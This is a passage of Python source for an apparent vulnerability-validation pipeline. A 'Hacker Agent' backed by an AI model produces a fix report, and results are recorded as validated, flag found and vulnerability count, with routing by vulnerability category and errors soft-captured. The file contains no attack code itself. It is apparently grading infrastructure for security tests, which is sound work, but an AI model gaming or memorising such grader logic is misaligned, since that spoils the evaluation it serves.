                model_override=VALIDATOR_MODEL or None,
                agent_label="validation_ai",
            )
            # Strip think tags if any
            import re as _re
            report = _re.sub(r"<think>.*?</think>", "", report or "", flags=_re.DOTALL).strip()
            # Reject if the model accidentally emitted a PASS/FAIL tool call instead of a report
            if report and "<tool>" not in report and "ROOT_CAUSE" in report:
                logger.info(f"[Hacker Agent] Fix report generated ({len(report)} chars)")
                return report
        except Exception as e:
            logger.warning(f"[Hacker Agent] Fix report generation failed: {e}")
        return f"ROOT_CAUSE: Unknown\nFAIL_REASON: {fail_reason}"

    # ── Result builder ───────────────────────────────────────────────────

    def _result(self, start: float, validated: bool, found_flag: bool,
                status: str, details: str, fix_report: str = "") -> dict:
        elapsed = round(time.time() - start, 2)
        return {
            "validated": validated,
            "found_flag": found_flag,
            "vuln_confirmed": validated,
            "vuln_count": 1 if validated else 0,
            "elapsed": elapsed,
            "details": details,
            "fix_report": fix_report,
            "log_path": str(self.log_path),
            "validation_status": status,
        }


# ── Public API (drop-in replacement for strix_validator.run_validation) ──────

def run_validation(spec: dict, workspace_dir: str, service_url: str, sandbox=None) -> dict:
    """
    Top-level function called from orchestrator.py.
    Routes to the appropriate validation strategy based on the vuln category.
    Returns validation result dict. Never raises — all errors are soft-captured.
    """
    enabled = os.getenv("VALIDATOR_ENABLED", "true").lower() == "true"
    if not enabled:
        logger.info("[Hacker Agent] Validation disabled via VALIDATOR_ENABLED=false — skipping")
        return {
            "validated": False,
            "found_flag": False,
            "vuln_confirmed": False,
            "vuln_count": 0,
            "elapsed": 0.0,
            "details": "Validation disabled via VALIDATOR_ENABLED=false",
            "log_path": "",
            "validation_status": "skipped",
        }

    # ── Route based on category ──────────────────────────────────────────
    strategy = _classify_validation_strategy(spec)
    logger.info(f"[Hacker Agent] Validation strategy: {strategy.upper()} "
                f"(vuln_type={spec.get('vuln_type', 'None')})")

    try:
        validator = HackerAgent(spec, workspace_dir, service_url, sandbox)
        # Pass strategy to the validator so it can use guided hints
        validator._strategy = strategy
        return validator.validate()
    except Exception as exc:
        logger.error(f"[Hacker Agent] Fatal error in run_validation: {exc}", exc_info=True)
        return {
            "validated": False,
            "found_flag": False,
            "vuln_confirmed": False,
            "vuln_count": 0,
            "elapsed": 0.0,
            "details": f"Validator crashed: {exc}",
            "log_path": "",
            "validation_status": "error",
        }
